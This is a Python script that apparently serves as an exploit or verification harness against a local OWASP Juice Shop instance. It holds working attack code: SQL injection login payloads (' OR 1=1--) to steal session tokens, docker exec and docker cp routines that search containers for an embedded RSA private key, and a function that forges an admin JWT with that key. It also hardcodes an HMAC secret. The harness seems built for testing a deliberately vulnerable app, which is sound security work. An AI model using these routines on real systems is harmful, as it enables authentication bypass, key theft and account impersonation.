import os, re, json, hmac, hashlib, subprocess, shutil
import urllib.parse
import requests

def _find_node():
    for n in ("node", "nodejs"):
        p = shutil.which(n)
        if p:
            return p
    for p in ("/usr/local/bin/node", "/usr/bin/node", "/usr/bin/nodejs"):
        if os.path.exists(p):
            return p
    return os.environ.get("NODE_BIN", "node")
NODE_BIN = _find_node()

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
VERIFY = os.path.join(ROOT, "fixes", "verify")
HARNESS = os.path.join(VERIFY, "fixed_crypto.mjs")
VULN = os.environ.get("VULN_URL", "http://127.0.0.1:3000")
LEGACY_HMAC_SECRET = "pa4qacea4VK9t9nGv7yZtwmj"

Z85 = "0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ.-:+=^!/*?&<>()[]{}@%$#"

def z85encode(b):
    while len(b) % 4:
        b += b"\x00"
    out = ""
    for i in range(0, len(b), 4):
        n = (b[i] << 24) | (b[i+1] << 16) | (b[i+2] << 8) | b[i+3]
        c = ""
        for _ in range(5):
            c = Z85[n % 85] + c; n //= 85
        out += c
    return out

def node(op, *args):
    r = subprocess.run([NODE_BIN, HARNESS, op, *map(str, args)],
                       cwd=VERIFY, capture_output=True, text=True, timeout=60)
    if r.returncode != 0:
        raise RuntimeError(f"node harness '{op}' failed ({NODE_BIN}): {r.stderr.strip()}")
    return r.stdout.strip()

def get(path, **kw):
    return requests.get(VULN + path, timeout=10, **kw)

NODE_FIND = (
    "const fs=require('fs'),p=require('path');"
    "function w(d){let r=[],e;try{e=fs.readdirSync(d)}catch(x){return r}"
    "for(const f of e){const fp=p.join(d,f);let s;try{s=fs.statSync(fp)}catch(x){continue}"
    "if(s.isDirectory()){if(!/node_modules|\\.git/.test(fp))r=r.concat(w(fp))}"
    "else if(/insecurity\\.(ts|js)$/.test(f))r.push(fp)}return r}"
    "let a=[];for(const R of ['/juice-shop','/app','.'])a=a.concat(w(R));"
    "for(const fp of a){let t;try{t=fs.readFileSync(fp,'utf8')}catch(x){continue}"
    "if(t.includes('BEGIN RSA PRIVATE KEY')){process.stdout.write(t);break}}"
)
NODE_BINS = ["node", "/nodejs/bin/node", "/usr/local/bin/node", "/usr/bin/node"]

def target_source():
    try:
        ids = subprocess.check_output(["docker", "ps", "-q"], text=True).split()
    except Exception:
        ids = []
    import tempfile
    for cid in ids:
        for nb in NODE_BINS:
            try:
                t = subprocess.check_output(["docker", "exec", cid, nb, "-e", NODE_FIND],
                                            text=True, stderr=subprocess.DEVNULL, timeout=40)
                if "BEGIN RSA PRIVATE KEY" in t:
                    return t
            except Exception:
                pass
        for path in ("/juice-shop/build/lib/insecurity.js", "/juice-shop/lib/insecurity.ts"):
            tmp = tempfile.mktemp()
            try:
                subprocess.check_output(["docker", "cp", f"{cid}:{path}", tmp], stderr=subprocess.DEVNULL)
                t = open(tmp, encoding="utf-8", errors="replace").read()
                if "BEGIN RSA PRIVATE KEY" in t:
                    return t
            except Exception:
                pass
    return os.environ.get("JS_SRC") and open(os.environ["JS_SRC"], encoding="utf-8").read() or ""

def private_key(src):
    m = re.search(r"-----BEGIN RSA PRIVATE KEY-----.*?-----END RSA PRIVATE KEY-----", src, re.S)
    return m.group(0).replace("\\r\\n", "\r\n").replace("\\n", "\n") if m else None

def login_sqli():
    for em in ("' OR 1=1--", "admin@juice-sh.op'--"):
        r = requests.post(VULN + "/rest/user/login", json={"email": em, "password": "x"}, timeout=10)
        if r.status_code == 200:
            a = r.json().get("authentication", {})
            return a.get("token"), a.get("bid")
    return None, None

def forge_admin_jwt(pk):
    import jwt as pyjwt, datetime
    now = int(datetime.datetime.now().timestamp())
    return pyjwt.encode({"status": "success",
                         "data": {"id": 1, "email": "admin@juice-sh.op", "role": "admin"},
                         "iat": now, "exp": now + 3600}, pk, algorithm="RS256")
